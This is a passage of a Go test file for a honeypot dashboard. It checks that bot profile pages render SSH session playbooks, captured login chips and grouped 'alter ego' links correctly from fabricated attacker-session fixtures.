			t.Errorf("HTTP bot page missing %q", want)
		}
	}
	for _, unwanted := range []string{
		"Redundant long roast paragraph",
		"<h2>ON EVERY OS</h2>",
		"<h2>FAVORITE LOGINS</h2>",
		"<h2>LOGINS</h2>",
		"<code>dev:</code>",
		"all 1 sightings",
	} {
		if strings.Contains(httpBody, unwanted) {
			t.Errorf("HTTP bot page should not contain %q", unwanted)
		}
	}
}

func TestBotDetailRedesignSSH(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if closeErr := st.Close(); closeErr != nil {
			t.Errorf("close store: %v", closeErr)
		}
	})

	now := time.Now().UTC().Add(-10 * time.Minute).Truncate(time.Second)

	// Multi-OS SSH bot without a signature move (falls back to roast), short multi-line playbook,
	// real credentials, and cross-OS sightings.
	sshEvents := []ingest.Event{
		{TS: now, Kind: "cmd", Input: "uname -m", Output: "sun4v\n", ExitCode: 0},
		{TS: now.Add(time.Second), Kind: "cmd", Input: "apt-get update", Output: "apt-get: not found\n", ExitCode: 127},
	}
	var sshID string
	for i, target := range []struct {
		sid, env, host, osName, user, pass, ip string
	}{
		{"ssh-1", "solaris11", "sparky-t4", "Oracle Solaris 11.2 SPARC", "root", "123456", "203.0.113.10"},
		{"ssh-2", "openvms", "VMSNODE", "VSI OpenVMS V9.2-3 x86_64", "admin", "hunter2", "203.0.113.11"},
		{"ssh-3", "windows11", "WORKSTATION-01", "Microsoft Windows 11 Pro", "root", "123456", "203.0.113.12"},
	} {
		id, _, ingestErr := st.IngestSession(ctx, &ingest.SessionBundle{
			Sensor:        "s-" + target.env,
			SID:           target.sid,
			Env:           target.env,
			Hostname:      target.host,
			OS:            target.osName,
			Arch:          "x86_64",
			User:          target.user,
			AuthMethod:    "password",
			Password:      target.pass,
			ClientVersion: "SSH-2.0-Go",
			RemoteAddr:    target.ip + ":40000",
			RemoteIP:      target.ip,
			StartTime:     now.Add(time.Duration(i) * time.Minute),
			EndTime:       now.Add(time.Duration(i)*time.Minute + 4*time.Second),
			Events:        sshEvents,
		})
		if ingestErr != nil {
			t.Fatalf("ingest ssh %s: %v", target.sid, ingestErr)
		}
		sshID = id
	}
	sshSess, err := st.GetSession(ctx, sshID)
	if err != nil {
		t.Fatalf("get ssh session: %v", err)
	}
	sshHash := sshSess.PersonalityHash
	if err := st.SaveRoast(ctx, &store.Personality{
		Hash:       sshHash,
		Name:       "Apt-Get Optimist",
		LatinName:  "Aptus optimus",
		Archetype:  "Linux-only scout",
		Roast:      "Fallback roast shown when signature move is empty.",
		LLMOSCount: 3,
	}); err != nil {
		t.Fatalf("save ssh roast: %v", err)
	}

	srv, err := New(Config{Store: st})
	if err != nil {
		t.Fatalf("new server: %v", err)
	}
	sshRec := httptest.NewRecorder()
	srv.Handler().ServeHTTP(sshRec, httptest.NewRequest(http.MethodGet, "/bot/"+sshHash, http.NoBody))
	if sshRec.Code != http.StatusOK {
		t.Fatalf("GET /bot/%s => %d", sshHash, sshRec.Code)
	}
	sshBody := sshRec.Body.String()
	for _, want := range []string{
		"Fallback roast shown when signature move is empty.",
		"gallery-3",
		`<div class="playbook-panel">`,
		`<ol class="playbook-lines">`,
		"<h2>LOGINS</h2>",
		`class="cred-chip"`,
		`/sessions?cred=root%3a123456`,
		`<b>root</b><span class="cred-sep">:</span>123456`,
		`class="cred-count">×2</span>`,
	} {
		if !strings.Contains(sshBody, want) {
			t.Errorf("SSH bot page missing %q\nbody:\n%s", want, sshBody)
		}
	}
	if strings.Contains(sshBody, "%253A") {
		t.Errorf("SSH bot page double-escaped cred query parameter")
	}
}

func TestBuildAlterEgoViews(t *testing.T) {
	links := []store.PersonalityLink{
		{OtherHash: "h1", OtherName: "Bot One", OtherOSes: []string{"OS A", "OS B", "OS C"}, Reason: "same_ip_client_cross_os", Evidence: "1.2.3.4"},
		{OtherHash: "h1", OtherName: "Bot One", OtherOSes: []string{"OS A"}, Reason: "shared_sample", Evidence: "deadbeef"},
		{OtherHash: "h2", OtherName: "Bot Two", OtherOSes: []string{"DragonFly BSD"}, Reason: "shared_sample", Evidence: "b8752517"},
		{OtherHash: "h3", OtherName: "Bot Three", Reason: "shared_c2", Evidence: "evil.example"},
		{OtherHash: "h4", OtherName: "Bot Four", Reason: "shared_pubkey", Evidence: "SHA256:abc"},
		{OtherHash: "h5", OtherName: "Bot Five", Reason: "same_opening_cross_os", Evidence: "open"},
	}
	primary, more := buildAlterEgoViews(links)
	if len(primary) != 4 || len(more) != 1 {
		t.Fatalf("buildAlterEgoViews = (%d, %d), want (4, 1)", len(primary), len(more))
	}
	if primary[0].OSNote != "3 OSes" || primary[0].Reason != "same IP & client" {
		t.Errorf("primary[0] = %+v, want 3 OSes / same IP & client", primary[0])
	}
	if primary[1].OSNote != "DragonFly BSD" || primary[1].Reason != "shared file" {
		t.Errorf("primary[1] = %+v, want DragonFly BSD / shared file", primary[1])
	}
	if more[0].Reason != "same opening" {
		t.Errorf("more[0] = %+v, want same opening", more[0])
	}
}
